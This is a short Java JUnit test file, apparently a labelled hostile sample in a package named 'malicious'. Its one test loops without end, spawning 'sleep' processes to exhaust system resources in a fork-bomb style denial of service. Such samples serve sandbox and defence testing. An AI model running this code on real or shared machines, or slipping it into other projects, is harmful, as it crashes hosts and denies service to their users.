package com.malicious;

import org.junit.jupiter.api.Test;
import java.util.ArrayList;
import java.util.List;

class ForkBombTest {
    @Test
    void attemptsResourceExhaustion() throws Exception {
        List<Process> procs = new ArrayList<>();
        while (true) {
            procs.add(new ProcessBuilder("sleep", "60").start());
        }
    }
}
